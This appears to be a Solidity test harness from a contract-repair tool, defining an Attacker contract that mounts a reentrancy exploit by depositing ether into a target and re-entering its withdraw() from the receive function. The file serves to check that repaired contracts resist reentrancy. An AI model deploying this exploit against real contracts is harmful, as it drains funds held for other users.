// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

/// Adversarial actor for CONDITIONAL equivalence checks, selected by SolSmith from the
/// Slither detector that motivated the repair. `attack` returns true iff the exploit
/// succeeded, so the same interface serves every vulnerability class.

contract Attacker {
    address public target;
    uint256 internal depth;
    bool    internal succeeded;

    function attack(address t) external payable returns (bool) {
        target = t; depth = 0; succeeded = false;
        (bool ok, ) = t.call{value: 1 ether}(abi.encodeWithSignature("deposit()"));
        if (!ok) return false;
        (ok, ) = t.call(abi.encodeWithSignature("withdraw()"));
        return succeeded;
    }

    receive() external payable {
        if (depth < 2) {
            depth++;
            (bool ok, ) = target.call(abi.encodeWithSignature("withdraw()"));
            if (ok) succeeded = true;   // re-entered before state was finalised
        }
    }
}
